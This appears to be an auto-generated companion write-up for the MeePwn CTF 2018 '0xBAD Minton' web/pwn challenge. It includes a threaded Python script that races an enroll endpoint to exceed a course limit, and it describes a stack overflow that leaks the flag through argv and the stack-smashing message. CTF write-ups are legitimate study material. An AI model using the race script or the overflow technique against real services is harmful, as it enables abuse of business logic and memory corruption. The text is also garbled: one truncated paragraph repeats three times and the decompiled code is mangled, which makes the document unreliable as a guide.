# 0xBAD Minton (web/pwn, 14 solved, 740p)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E1F81962736D2376`
> Repository: p4-team/ctf
> Original path: 2018-07-13-meepwn-ctf/pwn_badminton/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2018-07-13-meepwn-ctf/pwn_badminton/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** 2018 07 13 Meepwn CTF
**Difficulty:** 

## Description

First part of the task is on the Web side. We get access to some webpage where we can register, and sign-up for 0-3 "courses". There is really nothing more, no SQLi in forms or anything else. In the root of the page we get access to some interesting files: backend server binary Todo note Quickly complete netcat client version on {target_ip}:9997 We can connect via netcat to given endpoint, and the binary we just found is actually listening there for connections. Once we reverse engineer the binary a bit, we come to the conclusion, that we could exploit it, if we manage to sign-up for more than 3 courses. This has to be done on the web side. We thought that maybe a simple race condition wil

## Concept

First part of the task is on the Web side. We get access to some webpage where we can register, and sign-up for 0-3 "courses". There is really nothing more, no SQLi in forms or anything else. In the root of the page we get access to some interesting files: backend server binary Todo note Quickly complete netcat client version on {target_ip}:9997 We can connect via netcat to given endpoint, and the binary we just found is actually listening there for connections. Once we reverse engineer the binary a bit, we come to the conclusion, that we could exploit it, if we manage to sign-up for more than 3 courses. This has to be done on the web side. We thought that maybe a simple race condition wil

## Objective

Reproduce the documented solution for 0xBAD Minton (web/pwn, 14 solved, 740p) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Web part
- Pwn part

## Tools

netcat, python, pwntools, checksec

## Phases

### analysis: Web part

First part of the task is on the Web side. We get access to some webpage where we can register, and sign-up for 0-3 "courses". There is really nothing more, no SQLi in forms or anything else. In the root of the page we get access to some interesting files: backend server binary Todo note Quickly complete netcat client version on {target_ip}:9997 We can connect via netcat to given endpoint, and the binary we just found is actually listening there for connections. Once we reverse engineer the bi

```python
import threading
import requests
from queue import Queue

max = 100
threads = Queue()
init_barrier = threading.Barrier(max * 2)

def enroll(cookie):
    threads.get()
    init_barrier.wait()
    url = "http://{target_ip}/login.php?action=enroll"
    print(requests.get(url, cookies={"PHPSESSID": cookie}).text)
    threads.task_done()

def worker2(index):
    enroll("33hoabtfv6t8amoovlrjecqun5")

def worker(index):
    enroll("qq5kqe8lbeim1md44m2bnuajr4")

def main():
    for i in range(max):
        thread = threading.Thread(target=worker, args=[i])
        thread.daemon = True
        thread.start()
    for i in range(max):
        thread = threading.Thread(target=worker2, args=[i])
        thread.daemon = True
        thread.start()
    for i in range(max * 2):
        threads.put(i)
    threads.join()

main()
```

### analysis: Pwn part

Now to explain why we needed more than 3 sessions. The serwer allows us to load our user from mysql database using a token then input our courses names and print them. To do so, it allocates 3080 bytes on the stack: char s[3080]; // [rsp+290h] [rbp-C10h] ... if ( courses_num ) { for ( j = 0; j "); read(0, v3, 1024uLL); } } { int buf_4; // ST34_4 alarm(0x14u); setvbuf(stderr, 0LL, 2, 0LL); setvbuf(stdin, 0LL, 2, 0LL); setvbuf(stdout, 0LL, 2, 0LL); chdir((const char *)(unsigned int)"/home/badminto

Documented artifact:
Unfortunately we cannot just write the flag's pointer onto stack and then read read the outcome so we'll have to come up with something else.

Maybe we can use the stack cookie to our advantage?

https://github.com/ctfs/write-ups-2015/tree/master/32c3-ctf-2015/pwn/readme-200

By overwriting the pointers in argv and triggering stack smashing we could leak the flag as the programs name, let's try it out!

**Expected:** Now that we have more courses than space on stack we can try to overwrite some of the stack!

The flag is already read into a global variable for us, cool!
...
We're just basically hammering the whole stack with the flag's address.
...
It worked!

## Source

- Repository: `p4-team/ctf`
- Path: `2018-07-13-meepwn-ctf/pwn_badminton/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2018-07-13-meepwn-ctf/pwn_badminton/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
